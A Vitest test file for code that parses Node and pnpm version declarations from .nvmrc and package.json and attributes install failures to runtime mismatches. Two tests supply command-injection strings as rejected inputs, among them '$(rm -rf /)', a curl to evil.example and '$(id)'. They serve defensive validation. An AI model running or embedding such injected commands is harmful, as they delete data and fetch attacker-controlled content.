import { describe, expect, it } from 'vitest'
import {
    attributeRuntimeFailure,
    formatRuntimeResolutionLog,
    isSafeRuntimeRange,
    parseRuntimeResolution,
    resolveRuntimeResolution,
    type PlatformRuntimeVersions,
    type RawRuntimeDeclarationSources,
} from './runtime-declaration'

const platform: PlatformRuntimeVersions = { nodeVersion: '26.15.0', pnpmVersion: '11.18.0' }
const installFailure = {
    engineErrors: [{
        stage: 'verify',
        category: 'PRE_EXISTING_FAILURE',
        message: 'Pre-existing failure: pnpm install --frozen-lockfile — gyp ERR! not ok (better-sqlite3@13.2.0)',
    }],
}
const resolve = (sources: RawRuntimeDeclarationSources, runtime: PlatformRuntimeVersions = platform) =>
    resolveRuntimeResolution(sources, runtime)

const pkgJson = (value: Record<string, unknown>) => JSON.stringify(value)

describe('runtime declaration parsing & resolution (F1)', () => {
    it('momei fixture: .nvmrc wins over engines, packageManager parsed, both platform deviations reported', () => {
        const resolution = resolve({
            status: 'ok',
            nvmrc: '26.13.1\n',
            packageJson: pkgJson({
                engines: { node: '26.x' },
                packageManager: 'pnpm@11.17.0',
            }),
        })
        expect(resolution.declarationStatus).toBe('ok')
        expect(resolution.node).toMatchObject({
            tool: 'node',
            runtimeVersion: '26.15.0',
            declaredVersion: '26.13.1',
            declaredRange: null,
            source: 'nvmrc',
            declarationKind: 'exact',
            fallback: true,
            fallbackReason: 'not-preinstalled',
            deviation: true,
        })
        expect(resolution.pnpm).toMatchObject({
            tool: 'pnpm',
            runtimeVersion: '11.18.0',
            declaredVersion: '11.17.0',
            source: 'packageManager',
            declarationKind: 'exact',
            fallback: true,
            fallbackReason: 'not-preinstalled',
            deviation: true,
        })
        expect(resolution.warnings).toEqual([
            'node-declared-version-not-preinstalled',
            'pnpm-declared-version-not-preinstalled',
        ])
        expect(attributeRuntimeFailure(resolution, installFailure)).toEqual({
            kind: 'platform-runtime-deviation',
            tools: ['node', 'pnpm'],
            reason: 'declared-version-differs',
        })
        const log = formatRuntimeResolutionLog(resolution)
        expect(log).toContain('node runtime=26.15.0 declared=26.13.1 source=nvmrc')
        expect(log).toContain('pnpm runtime=11.18.0 declared=11.17.0 source=packageManager')
        expect(log).toContain('declarations=ok')
    })

    it('rss-image-download unverified fixture: no declarations falls back to platform with unknown attribution', () => {
        const resolution = resolve({ status: 'ok', nvmrc: null, packageJson: null })
        expect(resolution.node).toMatchObject({
            declarationKind: 'missing',
            source: null,
            fallback: true,
            fallbackReason: 'no-declaration',
            deviation: false,
        })
        expect(resolution.pnpm).toMatchObject({
            declarationKind: 'missing',
            fallback: true,
            fallbackReason: 'no-declaration',
            deviation: false,
        })
        expect(attributeRuntimeFailure(resolution, installFailure)).toEqual({
            kind: 'unknown',
            tools: [],
            reason: 'declarations-not-verified',
        })
    })

    it('matching declarations (including v prefix & packageManager hash suffix) yield target-repo-failure', () => {
        const resolution = resolve({
            status: 'ok',
            nvmrc: 'v26.15.0\r\n',
            packageJson: pkgJson({
                engines: { node: '>=26.15.0' },
                packageManager: 'pnpm@11.18.0+sha512.abcdef0123456789',
            }),
        })
        expect(resolution.node).toMatchObject({
            declaredVersion: '26.15.0',
            source: 'nvmrc',
            declarationKind: 'exact',
            fallback: false,
            fallbackReason: null,
            deviation: false,
        })
        expect(resolution.pnpm).toMatchObject({
            declaredVersion: '11.18.0',
            source: 'packageManager',
            declarationKind: 'exact',
            fallback: false,
            fallbackReason: null,
            deviation: false,
        })
        expect(attributeRuntimeFailure(resolution, installFailure)).toEqual({
            kind: 'target-repo-failure',
            tools: [],
            reason: 'declarations-match-runtime',
        })
    })

    it('range-only declaration is validated but never guessed as matched or deviating', () => {
        const resolution = resolve({
            status: 'ok',
            nvmrc: null,
            packageJson: pkgJson({
                engines: { node: '>=22.24.0 <27.0.0 || 26.x' },
                packageManager: 'pnpm@11.18.0',
            }),
        })
        expect(resolution.node).toMatchObject({
            declarationKind: 'range',
            source: 'engines.node',
            declaredVersion: null,
            declaredRange: '>=22.24.0 <27.0.0 || 26.x',
            fallback: true,
            fallbackReason: 'non-exact-declaration',
            deviation: false,
        })
        expect(resolution.pnpm.fallback).toBe(false)
        expect(attributeRuntimeFailure(resolution, installFailure)).toEqual({
            kind: 'unknown',
            tools: [],
            reason: 'declarations-not-verified',
        })
    })

    it('rejects malicious / malformed declarations without executing or echoing them', () => {
        const resources = '$(rm -rf /)\n; curl http://evil.example/x'
        const resolution = resolve({
            status: 'ok',
            nvmrc: resources,
            packageJson: pkgJson({
                engines: { node: '; curl http://evil.example/x' },
                packageManager: 'pnpm@$(id)',
            }),
        })
        expect(resolution.node).toMatchObject({
            declarationKind: 'invalid',
            declaredVersion: null,
            declaredRange: null,
            deviation: false,
            fallback: true,
            fallbackReason: 'invalid-declaration',
        })
        expect(resolution.pnpm).toMatchObject({
            declarationKind: 'invalid',
            declaredVersion: null,
            declaredRange: null,
            fallbackReason: 'invalid-declaration',
        })
        expect(resolution.warnings).toEqual(expect.arrayContaining([
            'node-nvmrc-invalid',
            'node-engines-invalid',
            'pnpm-package-manager-invalid',
        ]))
        const log = formatRuntimeResolutionLog(resolution)
        expect(log).not.toContain('rm -rf')
        expect(log).not.toContain('curl')
        expect(log).not.toContain('$(id)')
    })

    it('invalid JSON / non-object package.json does not crash and still lets .nvmrc win', () => {
        const invalidJson = resolve({ status: 'ok', nvmrc: '26.15.0', packageJson: '{bad json' })
        expect(invalidJson.node).toMatchObject({
            declarationKind: 'exact',
            declaredVersion: '26.15.0',
            source: 'nvmrc',
            fallback: false,
        })
        expect(invalidJson.pnpm.declarationKind).toBe('invalid')
        expect(invalidJson.warnings).toEqual(expect.arrayContaining([
            'package-json-invalid',
            'pnpm-package-manager-invalid',
        ]))

        const nonObject = resolve({ status: 'ok', nvmrc: null, packageJson: '[1,2,3]' })
        expect(nonObject.node.declarationKind).toBe('invalid')
        expect(nonObject.pnpm.declarationKind).toBe('invalid')
    })

    it('invalid .nvmrc falls through to valid engines.node (priority + warning)', () => {
        const resolution = resolve({
            status: 'ok',
            nvmrc: 'lts/*',
            packageJson: pkgJson({ engines: { node: '26.15.0' } }),
        })
        expect(resolution.node).toMatchObject({
            source: 'engines.node',
            declaredVersion: '26.15.0',
            declarationKind: 'exact',
            fallback: false,
        })
        expect(resolution.warnings).toContain('node-nvmrc-invalid')
    })

    it('major-only .nvmrc is treated as range (no exact match claim)', () => {
        const resolution = resolve({
            status: 'ok',
            nvmrc: '26',
            packageJson: pkgJson({ engines: { node: '26.15.0' } }),
        })
        expect(resolution.node).toMatchObject({
            source: 'nvmrc',
            declarationKind: 'range',
            declaredRange: '26',
            declaredVersion: null,
            fallback: true,
            fallbackReason: 'non-exact-declaration',
            deviation: false,
        })
    })

    it('non-string engines/packageManager values are invalid', () => {
        const resolution = resolve({
            status: 'ok',
            nvmrc: null,
            packageJson: pkgJson({
                engines: { node: ['26.15.0'] },
                packageManager: 123,
            }),
        })
        expect(resolution.node.declarationKind).toBe('invalid')
        expect(resolution.pnpm.declarationKind).toBe('invalid')
    })

    it('unavailable declaration source marks both tools unavailable and attribution unknown', () => {
        const resolution = resolve({ status: 'unavailable', unavailableReason: 'no-token' })
        expect(resolution.declarationStatus).toBe('unavailable')
        expect(resolution.declarationUnavailableReason).toBe('no-token')
        expect(resolution.node).toMatchObject({
            declarationKind: 'unavailable',
            fallback: true,
            fallbackReason: 'declarations-unavailable',
            deviation: false,
        })
        expect(resolution.pnpm.declarationKind).toBe('unavailable')
        expect(attributeRuntimeFailure(resolution, installFailure)).toEqual({
            kind: 'unknown',
            tools: [],
            reason: 'declarations-unavailable',
        })
    })

    it('missing platform runtime version blocks deviation claims', () => {
        const resolution = resolve(
            { status: 'ok', nvmrc: '26.15.0', packageJson: pkgJson({ packageManager: 'pnpm@11.18.0' }) },
            { nodeVersion: null, pnpmVersion: null },
        )
        expect(resolution.node).toMatchObject({
            runtimeVersion: null,
            fallback: true,
            fallbackReason: 'runtime-unavailable',
            deviation: false,
        })
        expect(resolution.pnpm.fallbackReason).toBe('runtime-unavailable')
        expect(resolution.warnings).toEqual(expect.arrayContaining([
            'node-platform-runtime-unavailable',
            'pnpm-platform-runtime-unavailable',
        ]))
        expect(attributeRuntimeFailure(resolution, installFailure)).toEqual({
            kind: 'unknown',
            tools: [],
            reason: 'declarations-not-verified',
        })
    })

    it('single-side platform runtime unknown never yields target-repo-failure', () => {
        const resolution = resolve(
            { status: 'ok', nvmrc: '26.15.0', packageJson: pkgJson({ packageManager: 'pnpm@11.18.0' }) },
            { nodeVersion: '26.15.0', pnpmVersion: null },
        )
        expect(resolution.node.fallback).toBe(false)
        expect(resolution.pnpm.fallbackReason).toBe('runtime-unavailable')
        expect(attributeRuntimeFailure(resolution, installFailure)).toEqual({
            kind: 'unknown',
            tools: [],
            reason: 'declarations-not-verified',
        })
    })

    it('only matches message fallback in install/fix/verify stages (report/fetch text is ignored)', () => {
        const resolution = resolve({
            status: 'ok',
            nvmrc: '26.13.1',
            packageJson: pkgJson({ packageManager: 'pnpm@11.17.0' }),
        })
        expect(attributeRuntimeFailure(resolution, {
            engineErrors: [{ stage: 'report', message: 'pnpm install --frozen-lockfile failed: gyp ERR! not ok' }],
        })).toBeNull()
        expect(attributeRuntimeFailure(resolution, {
            engineErrors: [{ stage: 'fetch', message: 'better-sqlite3 prebuild-install timeout' }],
        })).toBeNull()
        expect(attributeRuntimeFailure(resolution, {
            error: { code: 'execution_failed', message: 'commit hook printed: pnpm install failed / node-gyp' },
        })).toBeNull()
        expect(attributeRuntimeFailure(resolution, {
            engineErrors: [{ stage: 'fix', message: 'pnpm install failed: node-gyp rebuild' }],
        })).toEqual({
            kind: 'platform-runtime-deviation',
            tools: ['node', 'pnpm'],
            reason: 'declared-version-differs',
        })
    })

    it('caps exact version lengths to avoid snapshot/log amplification', () => {
        const longPrerelease = `26.15.0-${'a'.repeat(130)}`
        const resolution = resolve({
            status: 'ok',
            nvmrc: longPrerelease,
            packageJson: pkgJson({
                engines: { node: longPrerelease },
                packageManager: `pnpm@${longPrerelease}`,
            }),
        })
        expect(resolution.node.declarationKind).toBe('invalid')
        expect(resolution.node.declaredVersion).toBeNull()
        expect(resolution.pnpm.declarationKind).toBe('invalid')
        expect(resolution.pnpm.declaredVersion).toBeNull()
        expect(JSON.stringify(resolution)).not.toContain('a'.repeat(130))
    })

    it('rejected local file flags map to invalid declarations instead of missing', () => {
        const resolution = resolve({
            status: 'ok',
            nvmrc: null,
            nvmrcRejected: true,
            packageJson: null,
            packageJsonRejected: true,
            sourceWarnings: ['nvmrc-not-regular-file', 'package-json-too-large'],
        })
        expect(resolution.node).toMatchObject({
            declarationKind: 'invalid',
            fallbackReason: 'invalid-declaration',
        })
        expect(resolution.pnpm).toMatchObject({
            declarationKind: 'invalid',
            fallbackReason: 'invalid-declaration',
        })
        expect(resolution.warnings).toEqual(expect.arrayContaining([
            'nvmrc-not-regular-file',
            'package-json-too-large',
        ]))
    })

    it('does not attribute unrelated failures (no install/verification signal → null)', () => {
        const resolution = resolve({
            status: 'ok',
            nvmrc: '26.13.1',
            packageJson: pkgJson({ packageManager: 'pnpm@11.17.0' }),
        })
        expect(attributeRuntimeFailure(resolution, { error: { code: 'execution_timeout', message: '操作超时' } })).toBeNull()
        expect(attributeRuntimeFailure(resolution, {})).toBeNull()
        expect(attributeRuntimeFailure(resolution, {
            error: { code: 'clone_timeout', message: 'git clone failed' },
        })).toBeNull()
        expect(attributeRuntimeFailure(resolution, {
            engineErrors: [{ category: 'COMMIT_FAILED', message: 'nothing to commit' }],
        })).toBeNull()
    })

    it('validates safe range whitelist and token budget', () => {
        expect(isSafeRuntimeRange('>=22.24.0 <27.0.0')).toBe(true)
        expect(isSafeRuntimeRange('^22.24.0 || ^24.24.0 || ^26.15.0')).toBe(true)
        expect(isSafeRuntimeRange('26.x')).toBe(true)
        expect(isSafeRuntimeRange('$(curl x)')).toBe(false)
        expect(isSafeRuntimeRange('>=20; rm -rf /')).toBe(false)
        expect(isSafeRuntimeRange('>=20\n<27')).toBe(false)
        expect(isSafeRuntimeRange(Array.from({ length: 13 }, () => '>=20').join(' '))).toBe(false)
        expect(isSafeRuntimeRange('a'.repeat(129))).toBe(false)
    })

    it('parseRuntimeResolution round-trips valid snapshots and fails closed on malformed payloads', () => {
        const resolution = resolve({ status: 'ok', nvmrc: '26.13.1', packageJson: null })
        expect(parseRuntimeResolution(JSON.stringify(resolution))).toEqual(resolution)
        expect(parseRuntimeResolution(null)).toBeNull()
        expect(parseRuntimeResolution('not-json')).toBeNull()
        expect(parseRuntimeResolution(JSON.stringify({ schemaVersion: 2 }))).toBeNull()
        expect(parseRuntimeResolution(JSON.stringify({
            ...resolution,
            node: { ...resolution.node, declarationKind: 'bogus' },
        }))).toBeNull()
        expect(parseRuntimeResolution(JSON.stringify({
            ...resolution,
            attribution: { kind: 'bogus', tools: [], reason: 'x' },
        }))).toBeNull()
        expect(parseRuntimeResolution(JSON.stringify({
            ...resolution,
            node: { ...resolution.node, source: 'evil' },
        }))).toBeNull()
        expect(parseRuntimeResolution(JSON.stringify({
            ...resolution,
            node: { ...resolution.node, fallbackReason: 'made-up' },
        }))).toBeNull()
        expect(parseRuntimeResolution(JSON.stringify({
            ...resolution,
            attribution: { kind: 'unknown', tools: [], reason: 'made-up' },
        }))).toBeNull()
        expect(parseRuntimeResolution(JSON.stringify({
            ...resolution,
            warnings: Array.from({ length: 65 }, (_, i) => `w-${i}`),
        }))).toBeNull()
    })
})
